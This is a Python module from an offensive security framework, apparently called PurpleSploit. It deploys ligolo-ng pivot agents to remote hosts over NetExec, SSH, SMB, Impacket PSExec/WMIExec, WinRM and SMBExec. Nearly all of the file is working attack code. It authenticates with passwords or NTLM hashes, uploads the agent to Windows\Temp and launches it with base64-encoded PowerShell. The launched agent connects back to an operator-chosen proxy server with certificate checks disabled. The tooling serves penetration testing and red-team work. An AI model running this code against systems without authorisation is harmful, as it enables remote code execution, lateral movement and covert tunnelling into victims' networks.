"""
Ligolo Pivot Deployment Module

Deploy ligolo-ng agents to target systems for network pivoting.
Supports multiple deployment methods: NXC, SSH, SMB, PSExec, WMIExec,
WinRM, and SMBExec.
"""

from purplesploit.core.module import BaseModule
import subprocess
import re
import shutil
import sys
import secrets
import tempfile
import base64
import time
from pathlib import Path
from typing import Dict, Any, List
from ._ssh import deploy_over_ssh


class LigoloDeployModule(BaseModule):
    """
    Ligolo Pivot Deployment - Deploy ligolo-ng agents for network pivoting.

    Deploys the ligolo-ng agent to target systems using various methods
    based on available access and target OS.
    """

    def __init__(self, framework):
        super().__init__(framework)

    @property
    def name(self) -> str:
        return "Ligolo Pivot Deploy"

    @property
    def description(self) -> str:
        return "Deploy ligolo-ng agents to targets for network pivoting"

    @property
    def author(self) -> str:
        return "PurpleSploit Team"

    @property
    def category(self) -> str:
        return "deploy"

    def get_operations(self) -> List[Dict[str, Any]]:
        """Return list of Ligolo deployment operations."""
        return [
            {
                "name": "Deploy via NXC",
                "description": "Deploy ligolo-ng agent using NetExec (NXC) - Windows targets",
                "handler": self.deploy_via_nxc,
                "optional": ["USERNAME", "PASSWORD", "DOMAIN", "HASH", "LIGOLO_SERVER"],
            },
            {
                "name": "Deploy via SSH",
                "description": "Deploy ligolo-ng agent via SSH - Linux/Unix targets",
                "handler": self.deploy_via_ssh,
                "optional": ["USERNAME", "SSH_KEY", "LIGOLO_SERVER"],
            },
            {
                "name": "Deploy via SMB",
                "description": "Deploy ligolo-ng agent via SMB share upload - Windows targets",
                "handler": self.deploy_via_smb,
                "optional": ["USERNAME", "PASSWORD", "DOMAIN", "LIGOLO_SERVER"],
            },
            {
                "name": "Deploy via PSExec",
                "description": "Deploy ligolo-ng agent using Impacket PSExec - Windows targets",
                "handler": self.deploy_via_psexec,
                "optional": ["USERNAME", "PASSWORD", "DOMAIN", "HASH", "LIGOLO_SERVER"],
            },
            {
                "name": "Deploy via WMIExec",
                "description": "Deploy ligolo-ng agent using Impacket WMIExec - Windows targets",
                "handler": self.deploy_via_wmiexec,
                "optional": ["USERNAME", "PASSWORD", "DOMAIN", "HASH", "LIGOLO_SERVER"],
            },
            {
                "name": "Deploy via WinRM",
                "description": "Upload and launch ligolo-ng agent over WinRM",
                "handler": self.deploy_via_winrm,
                "optional": ["USERNAME", "PASSWORD", "DOMAIN", "HASH", "LIGOLO_SERVER"],
            },
            {
                "name": "Deploy via SMBExec",
                "description": "Upload over SMB and launch with NetExec's SMBExec backend",
                "handler": self.deploy_via_smbexec,
                "optional": ["USERNAME", "PASSWORD", "DOMAIN", "HASH", "LIGOLO_SERVER"],
            },
        ]

    def _init_options(self):
        """Initialize module-specific options."""
        super()._init_options()
        # Transport is selected by the operation itself.  Ligolo deployments
        # do not consume the legacy generic RPORT/URL fields, so do not publish
        # controls that could suggest otherwise on web, CLI, or TUI.
        self.options.pop("RPORT", None)
        self.options.pop("URL", None)

        self.options.update({
            "RHOST": {
                "value": None,
                "required": True,
                "description": "Target host IP address",
                "default": None
            },
            "USERNAME": {
                "value": None,
                "required": False,
                "description": "Username for authentication",
                "default": None
            },
            "PASSWORD": {
                "value": None,
                "required": False,
                "description": "Password for authentication",
                "default": None
            },
            "DOMAIN": {
                "value": "",
                "required": False,
                "description": "Domain for Windows authentication",
                "default": ""
            },
            "HASH": {
                "value": None,
                "required": False,
                "description": "NTLM hash for authentication",
                "default": None
            },
            "SSH_KEY": {
                "value": None,
                "required": False,
                "description": "SSH private key path (for SSH deployment)",
                "default": None
            },
            "LOCAL_FILE": {
                "value": None,
                "required": True,
                "description": "Path to ligolo-ng agent binary",
                "default": None
            },
            "LIGOLO_SERVER": {
                "value": "127.0.0.1:11601",
                "required": False,
                "description": "Ligolo-ng proxy server address (IP:PORT)",
                "default": "127.0.0.1:11601"
            }
        })

    def deploy_via_nxc(self) -> Dict[str, Any]:
        """Deploy ligolo-ng agent via NetExec (NXC)."""
        self.log("Deploying Ligolo agent via NetExec...")

        rhost = self.get_option("RHOST")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        domain = self.get_option("DOMAIN")
        hash_val = self.get_option("HASH")
        local_file = self.get_option("LOCAL_FILE")
        ligolo_server = self.get_option("LIGOLO_SERVER")

        if not all([rhost, username, local_file]):
            return {
                "success": False,
                "error": "Missing required options: RHOST, USERNAME, LOCAL_FILE"
            }

        try:
            # Build NXC command for upload
            remote_name = self._agent_filename(local_file, windows=True)
            remote_path = f"C:\\Windows\\Temp\\{remote_name}"
            # NXC's --put-file destination is relative to its C$ share.
            upload_path = f"Windows\\Temp\\{remote_name}"
            cmd = ["nxc", "smb", rhost, "-u", username]

            if domain:
                cmd.extend(["-d", domain])

            if hash_val:
                cmd.extend(["-H", hash_val])
            elif password:
                cmd.extend(["-p", password])
            else:
                return {"success": False, "error": "No PASSWORD or HASH provided"}

            # Upload file
            cmd.extend(["--put-file", local_file, upload_path])

            self.log(f"Uploading Ligolo agent to {rhost}...")
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=120)

            # NXC may exit 0 after printing a per-host SMB failure.
            if result.returncode != 0 or not re.search(
                r"\[\+\].*Created file\b", result.stdout or ""
            ):
                return {
                    "success": False,
                    "error": "Upload failed or was not confirmed by NXC"
                }

            # Execute agent
            exec_cmd = ["nxc", "smb", rhost, "-u", username]

            if domain:
                exec_cmd.extend(["-d", domain])

            if hash_val:
                exec_cmd.extend(["-H", hash_val])
            else:
                exec_cmd.extend(["-p", password])

            # The agent is long-lived. Detach it from the NXC command shell so
            # a healthy tunnel does not make the deployment command time out.
            exec_cmd.extend(["-x", f'cmd /c start "" /b {remote_path} -connect {ligolo_server} -ignore-cert -retry'])

            self.log("Executing Ligolo agent...")
            exec_result = subprocess.run(exec_cmd, capture_output=True, text=True, timeout=60)

            if exec_result.returncode != 0 or not re.search(
                r"\[\+\].*Executed command via\b", exec_result.stdout or ""
            ):
                return {"success": False, "error": "Agent launch failed"}

            self.log("Ligolo agent deployed successfully", "success")
            return {
                "success": True,
                "output": "Agent launch acknowledged by NXC",
                "method": "nxc",
                "remote_path": remote_path
            }

        except Exception:
            return {
                "success": False,
                "error": "NXC deployment failed"
            }

    def deploy_via_ssh(self) -> Dict[str, Any]:
        """Deploy ligolo-ng agent via verified, noninteractive OpenSSH."""
        self.log("Deploying Ligolo agent via SSH...")

        rhost = self.get_option("RHOST")
        username = self.get_option("USERNAME")
        local_file = self.get_option("LOCAL_FILE")
        ligolo_server = self.get_option("LIGOLO_SERVER")

        if not all([rhost, username, local_file]):
            return {
                "success": False,
                "error": "Missing required options: RHOST, USERNAME, LOCAL_FILE"
            }

        result = deploy_over_ssh(
            self, host=rhost, username=username, local_file=local_file,
            remote_path="/tmp/ligolo-agent",
            arguments=["-connect", str(ligolo_server), "-ignore-cert", "-retry"],
            execute=True, background=True, timeout=60,
        )
        result.setdefault("method", "ssh")
        return result

    def deploy_via_smb(self) -> Dict[str, Any]:
        """Deploy ligolo-ng agent via SMB."""
        self.log("Deploying Ligolo agent via SMB...")

        rhost = self.get_option("RHOST")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        domain = self.get_option("DOMAIN")
        local_file = self.get_option("LOCAL_FILE")
        ligolo_server = self.get_option("LIGOLO_SERVER")

        if not all([rhost, username, password, local_file]):
            return {
                "success": False,
                "error": "Missing required options: RHOST, USERNAME, PASSWORD, LOCAL_FILE"
            }

        try:
            # Upload via SMB
            upload_result = self._upload_via_smb(
                rhost, username, password, domain, local_file,
                self._agent_filename(local_file, windows=True),
            )

            if not upload_result["success"]:
                return upload_result

            # Execute via WMI
            exec_result = self._execute_via_wmi(
                rhost, username, password, domain, None,
                upload_result["remote_path"],
                f"-connect {ligolo_server} -ignore-cert -retry"
            )

            if exec_result["success"]:
                self.log("Ligolo agent deployed successfully", "success")

            return exec_result

        except Exception as e:
            return {
                "success": False,
                "error": f"SMB deployment failed: {str(e)}"
            }

    def deploy_via_psexec(self) -> Dict[str, Any]:
        """Deploy ligolo-ng agent via PSExec."""
        self.log("Deploying Ligolo agent via PSExec...")

        rhost = self.get_option("RHOST")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        domain = self.get_option("DOMAIN")
        hash_val = self.get_option("HASH")
        local_file = self.get_option("LOCAL_FILE")
        ligolo_server = self.get_option("LIGOLO_SERVER")

        if not all([rhost, username, local_file]):
            return {
                "success": False,
                "error": "Missing required options: RHOST, USERNAME, LOCAL_FILE"
            }

        try:
            if not hash_val and not password:
                return {"success": False, "error": "No PASSWORD or HASH provided"}
            tool = self._impacket_tool("psexec")
            if not tool:
                return {"success": False, "error": "PSExec dependency is not installed"}
            target, auth_flags = self._impacket_target(
                str(rhost), str(username), password, str(domain or ""), hash_val,
            )

            # Execute via PSExec with file copy
            remote_name = self._agent_filename(local_file, windows=True)
            cmd = [
                tool,
                target,
                *auth_flags,
                "-c", local_file,
                f"{remote_name} -connect {ligolo_server} -ignore-cert -retry"
            ]

            self.log("Deploying via PSExec...")
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=120)

            if "Impacket" in result.stdout or result.returncode == 0:
                self.log("Ligolo agent deployed successfully", "success")
                return {
                    "success": True,
                    "output": result.stdout,
                    "method": "psexec"
                }
            else:
                return {
                    "success": False,
                    "error": f"PSExec failed: {result.stderr}"
                }

        except Exception as e:
            return {
                "success": False,
                "error": f"PSExec deployment failed: {str(e)}"
            }

    def deploy_via_wmiexec(self) -> Dict[str, Any]:
        """Deploy ligolo-ng agent via WMIExec."""
        self.log("Deploying Ligolo agent via WMIExec...")

        rhost = self.get_option("RHOST")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        domain = self.get_option("DOMAIN")
        hash_val = self.get_option("HASH")
        local_file = self.get_option("LOCAL_FILE")
        ligolo_server = self.get_option("LIGOLO_SERVER")

        if not all([rhost, username, local_file]):
            return {
                "success": False,
                "error": "Missing required options: RHOST, USERNAME, LOCAL_FILE"
            }

        try:
            # Upload via SMB
            upload_result = self._upload_via_smb(
                rhost, username, password, domain, local_file,
                self._agent_filename(local_file, windows=True),
            )

            if not upload_result["success"]:
                return upload_result

            # Execute via WMI
            exec_result = self._execute_via_wmi(
                rhost, username, password, domain, hash_val,
                upload_result["remote_path"],
                f"-connect {ligolo_server} -ignore-cert -retry"
            )

            if exec_result["success"]:
                self.log("Ligolo agent deployed successfully", "success")

            return exec_result

        except Exception as e:
            return {
                "success": False,
                "error": f"WMIExec deployment failed: {str(e)}"
            }

    def deploy_via_winrm(self) -> Dict[str, Any]:
        """Upload and launch the Windows agent through NetExec's WinRM transport."""
        self.log("Deploying Ligolo agent via WinRM...")

        rhost = self.get_option("RHOST")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        domain = self.get_option("DOMAIN")
        hash_val = self.get_option("HASH")
        local_file = self.get_option("LOCAL_FILE")
        ligolo_server = self.get_option("LIGOLO_SERVER")
        if not all([rhost, username, local_file]):
            return {
                "success": False,
                "error": "Missing required options: RHOST, USERNAME, LOCAL_FILE",
            }
        if not password and not hash_val:
            return {"success": False, "error": "No PASSWORD or HASH provided"}

        remote_name = self._agent_filename(local_file, windows=True)
        remote_path = f"C:\\Windows\\Temp\\{remote_name}"
        # NetExec's WinRM copy API takes a rooted path (its own help uses
        # ``\Windows\Temp\file``); a drive-qualified destination can be logged as
        # uploaded even though it is not subsequently executable at C:\Windows.
        upload_path = f"\\Windows\\Temp\\{remote_name}"
        auth = self._nxc_auth(username, password, domain, hash_val)
        upload_cmd = [
            "nxc", "winrm", str(rhost), *auth,
            "--put-file", str(local_file), upload_path,
        ]
        # Win32_Process.Create makes WMI own the child instead of the transient
        # WinRM shell. ``cmd /c start`` inherits the output handles (hang), while
        # Start-Process children are terminated when the WinRM job closes.
        ps_path = remote_path.replace("'", "''")
        ps_server = str(ligolo_server).replace("'", "''")
        launch = (
            "$r=Invoke-CimMethod -ClassName Win32_Process -MethodName Create "
            f"-Arguments @{{CommandLine='{ps_path} -connect {ps_server} "
            "-ignore-cert -retry'};"
            "if($r.ReturnValue -ne 0){throw ('process_create_'+$r.ReturnValue)};"
            "'PS_LIGOLO_LAUNCHED:'+$r.ProcessId"
        )
        launch_cmd = ["nxc", "winrm", str(rhost), *auth, "-X", launch]
        try:
            uploaded = subprocess.run(
                upload_cmd, capture_output=True, text=True, timeout=180,
            )
            upload_text = "\n".join((uploaded.stdout or "", uploaded.stderr or ""))
            if uploaded.returncode != 0 or not re.search(
                r"\[\+\].*\buploaded to\b", upload_text, re.IGNORECASE,
            ):
                return {
                    "success": False,
                    "error": "WinRM upload failed or was not confirmed",
                    "stage": "upload",
                }
            local_path = Path(str(local_file))
            try:
                local_size = local_path.stat().st_size
            except OSError:
                return {"success": False, "error": "LOCAL_FILE is not readable"}
            probe = (
                f"$p='{ps_path}';"
                f"if((Test-Path -LiteralPath $p) -and ((Get-Item -LiteralPath $p).Length -eq {local_size}))"
                "{'PS_LIGOLO_UPLOAD_VERIFIED'}else{throw 'upload_verification_failed'}"
            )
            probe_cmd = ["nxc", "winrm", str(rhost), *auth, "-X", probe]
            probed = subprocess.run(
                probe_cmd, capture_output=True, text=True, timeout=90,
            )
            probe_text = "\n".join((probed.stdout or "", probed.stderr or ""))
            if probed.returncode != 0 or "PS_LIGOLO_UPLOAD_VERIFIED" not in probe_text:
                return {
                    "success": False,
                    "error": "WinRM upload was acknowledged but integrity verification failed",
                    "stage": "verify",
                }
            launched = subprocess.run(
                launch_cmd, capture_output=True, text=True, timeout=90,
            )
            launch_text = "\n".join((launched.stdout or "", launched.stderr or ""))
            if launched.returncode != 0 or not re.search(
                r"PS_LIGOLO_LAUNCHED:\d+", launch_text,
            ):
                return {
                    "success": False,
                    "error": "WinRM launch failed or was not confirmed",
                    "stage": "launch",
                }
            return {
                "success": True,
                "output": "Agent launch acknowledged by WinRM",
                "method": "winrm",
                "remote_path": remote_path,
            }
        except Exception:
            return {"success": False, "error": "WinRM deployment failed"}

    def deploy_via_smbexec(self) -> Dict[str, Any]:
        """Upload over SMB and launch the agent through Impacket SMBExec."""
        self.log("Deploying Ligolo agent via SMBExec...")

        rhost = self.get_option("RHOST")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        domain = self.get_option("DOMAIN")
        hash_val = self.get_option("HASH")
        local_file = self.get_option("LOCAL_FILE")
        ligolo_server = self.get_option("LIGOLO_SERVER")
        if not all([rhost, username, local_file]):
            return {
                "success": False,
                "error": "Missing required options: RHOST, USERNAME, LOCAL_FILE",
            }
        if not password and not hash_val:
            return {"success": False, "error": "No PASSWORD or HASH provided"}

        try:
            upload = self._upload_for_smbexec(
                str(rhost), str(username), password, str(domain or ""), hash_val,
                str(local_file), self._agent_filename(local_file, windows=True),
            )
            if not upload.get("success"):
                return upload
            result = self._execute_via_smbexec(
                str(rhost), str(username), password, str(domain or ""), hash_val,
                upload["remote_path"],
                f"-connect {ligolo_server} -ignore-cert -retry",
            )
            if result.get("success"):
                self.log("Ligolo agent deployed successfully", "success")
            return result
        except Exception:
            return {"success": False, "error": "SMBExec deployment failed"}

    def _upload_via_smb(self, rhost: str, username: str, password: str,
                        domain: str, local_file: str, remote_filename: str) -> Dict[str, Any]:
        """Helper method to upload file via SMB."""
        share = "C$"
        remote_path = f"Windows\\Temp\\{remote_filename}"
        full_remote_path = f"C:\\{remote_path}"

        auth_user = f"{domain}/{username}" if domain else username
        auth_string = f"{auth_user}%{password}"

        cmd = [
            "smbclient",
            f"//{rhost}/{share}",
            "-U", auth_string,
            "-c", f"put {local_file} {remote_path}"
        ]

        self.log(f"Uploading via SMB to {rhost}...")
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=60)

        if result.returncode == 0:
            self.log("Upload successful", "success")
            return {
                "success": True,
                "remote_path": full_remote_path,
                "method": "smb"
            }
        else:
            return {
                "success": False,
                "error": f"SMB upload failed: {result.stderr}"
            }

    @staticmethod
    def _nxc_auth(username: str, password: str | None, domain: str,
                  hash_val: str | None) -> List[str]:
        auth = ["-u", str(username)]
        if domain:
            auth.extend(["-d", str(domain)])
        if hash_val:
            auth.extend(["-H", str(hash_val)])
        elif password:
            auth.extend(["-p", str(password)])
        return auth

    @staticmethod
    def _agent_filename(local_file: str, *, windows: bool) -> str:
        """Return a shell-safe remote basename that matches the copied file."""
        name = Path(str(local_file)).name
        if not re.fullmatch(r"[A-Za-z0-9._-]+", name):
            return "ligolo-agent.exe" if windows else "ligolo-agent"
        if windows and not name.lower().endswith(".exe"):
            name += ".exe"
        return name

    @staticmethod
    def _impacket_tool(name: str) -> str | None:
        """Resolve both distro and pip names from the active Python environment."""
        for candidate in (f"impacket-{name}", f"{name}.py"):
            found = shutil.which(candidate)
            if found:
                return found
        sibling = Path(sys.executable).with_name(f"{name}.py")
        return str(sibling) if sibling.is_file() else None

    @staticmethod
    def _impacket_target(rhost: str, username: str, password: str | None,
                         domain: str, hash_val: str | None) -> tuple[str, List[str]]:
        identity = f"{domain}/{username}" if domain else username
        if password and not hash_val:
            identity += f":{password}"
        identity += f"@{rhost}"
        flags: List[str] = []
        if hash_val:
            hashes = str(hash_val) if ":" in str(hash_val) else f":{hash_val}"
            flags.extend(["-hashes", hashes])
        return identity, flags

    def _upload_for_smbexec(self, rhost: str, username: str,
                            password: str | None, domain: str,
                            hash_val: str | None, local_file: str,
                            remote_filename: str) -> Dict[str, Any]:
        """Upload the agent, retaining hash-only support through NetExec SMB."""
        if password:
            return self._upload_via_smb(
                rhost, username, password, domain, local_file, remote_filename,
            )
        remote_share_path = f"Windows\\Temp\\{remote_filename}"
        cmd = [
            "nxc", "smb", rhost,
            *self._nxc_auth(username, password, domain, hash_val),
            "--put-file", local_file, remote_share_path,
        ]
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=120)
        text = "\n".join((result.stdout or "", result.stderr or ""))
        if result.returncode != 0 or not re.search(
            r"\[\+\].*Created file\b", text, re.IGNORECASE,
        ):
            return {
                "success": False,
                "error": "SMB upload failed or was not confirmed",
                "stage": "upload",
            }
        return {
            "success": True,
            "remote_path": f"C:\\{remote_share_path}",
            "method": "smb",
        }

    def _execute_via_smbexec(self, rhost: str, username: str,
                             password: str | None, domain: str,
                             hash_val: str | None, remote_path: str,
                             args: str) -> Dict[str, Any]:
        marker_name = f".ps-ligolo-{secrets.token_hex(6)}.pid"
        marker_path = f"C:\\Windows\\Temp\\{marker_name}"
        marker_share_path = f"\\Windows\\Temp\\{marker_name}"
        # The command line is interpolated into a single-quoted PowerShell string;
        # double any single quotes so a crafted LIGOLO_SERVER / args / remote_path
        # cannot terminate the string and inject PowerShell (the WMI path already
        # does this). Base64 EncodedCommand preserves the escaped content verbatim.
        command_line = f"{remote_path} {args}".strip().replace("'", "''")
        script = (
            "$r=Invoke-CimMethod -ClassName Win32_Process -MethodName Create "
            f"-Arguments @{{CommandLine='{command_line}'}};"
            "if($r.ReturnValue -ne 0){throw ('process_create_'+$r.ReturnValue)};"
            f"[IO.File]::WriteAllText('{marker_path}',[string]$r.ProcessId,"
            "[Text.Encoding]::ASCII)"
        )
        encoded = base64.b64encode(script.encode("utf-16le")).decode("ascii")
        command = f"powershell.exe -NoProfile -NonInteractive -EncodedCommand {encoded}"
        auth = self._nxc_auth(username, password, domain, hash_val)
        cmd = [
            "nxc", "smb", rhost,
            *auth,
            "--exec-method", "smbexec", "--no-output", "-x", command,
        ]
        result = subprocess.run(
            cmd, capture_output=True, text=True, timeout=120,
        )
        combined = "\n".join((result.stdout or "", result.stderr or ""))
        failed = re.search(
            r"(?:STATUS_|access denied|logon failure|connection.*failed|critical:)",
            combined, re.IGNORECASE,
        )
        if (result.returncode != 0 or failed or not re.search(
                r"\[\+\].*Executed command via smbexec", combined, re.IGNORECASE)):
            return {
                "success": False,
                "error": "SMBExec launch failed",
                "stage": "launch",
            }
        with tempfile.TemporaryDirectory(prefix="purplesploit-ligolo-") as directory:
            local_marker = Path(directory) / marker_name
            auth_user = f"{domain}/{username}" if domain else username
            secret = password or str(hash_val or "").split(":")[-1]
            smb_auth = f"{auth_user}%{secret}"
            fetch_cmd = ["smbclient", f"//{rhost}/C$", "-U", smb_auth]
            if hash_val and not password:
                fetch_cmd.append("--pw-nt-hash")
            fetch_cmd.extend([
                "-c", f'get {marker_share_path.lstrip(chr(92))} {local_marker}',
            ])
            fetched = None
            pid = ""
            for _ in range(30):
                fetched = subprocess.run(
                    fetch_cmd, capture_output=True, text=True, timeout=90,
                )
                try:
                    marker_bytes = local_marker.read_bytes()
                    encoding = "utf-16le" if b"\x00" in marker_bytes else "utf-8"
                    marker_text = marker_bytes.decode(encoding, errors="replace")
                except OSError:
                    marker_text = ""
                stripped = marker_text.strip()
                process_id = re.search(r"ProcessId\s*=\s*(\d+)", marker_text)
                pid = stripped if stripped.isdecimal() else (
                    process_id.group(1) if process_id else ""
                )
                if fetched.returncode == 0 and pid.isdecimal() and int(pid) > 0:
                    break
                time.sleep(1.0)
            if not pid.isdecimal() or int(pid) <= 0:
                return {
                    "success": False,
                    "error": "SMBExec launch was acknowledged but PID proof was unavailable",
                    "stage": "verify",
                }
        delete_cmd = ["smbclient", f"//{rhost}/C$", "-U", smb_auth]
        if hash_val and not password:
            delete_cmd.append("--pw-nt-hash")
        delete_cmd.extend(["-c", f'del {marker_share_path.lstrip(chr(92))}'])
        subprocess.run(delete_cmd, capture_output=True, text=True, timeout=60)
        return {
            "success": True,
            "output": "Agent launch acknowledged by SMBExec",
            "method": "smbexec",
            "remote_path": remote_path,
            "pid": int(pid),
        }

    def _execute_via_wmi(self, rhost: str, username: str, password: str,
                         domain: str, hash_val: str, remote_path: str,
                         args: str) -> Dict[str, Any]:
        """Helper method to execute file via WMI."""
        if not hash_val and not password:
            return {"success": False, "error": "No PASSWORD or HASH provided"}
        tool = self._impacket_tool("wmiexec")
        if not tool:
            return {"success": False, "error": "WMIExec dependency is not installed"}
        target, auth_flags = self._impacket_target(
            str(rhost), str(username), password, str(domain or ""), hash_val,
        )

        exec_command = f"{remote_path} {args}".strip()

        cmd = [
            tool,
            target,
            *auth_flags,
            exec_command
        ]

        self.log("Executing via WMI...")
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=120)

        if result.returncode == 0 or "Impacket" in result.stdout:
            self.log("Execution successful", "success")
            return {
                "success": True,
                "output": result.stdout,
                "method": "wmiexec"
            }
        else:
            return {
                "success": False,
                "error": f"WMI execution failed: {result.stderr}"
            }

    def run(self) -> Dict[str, Any]:
        """Run the module."""
        return {
            "success": True,
            "message": "Select a deployment operation to continue"
        }
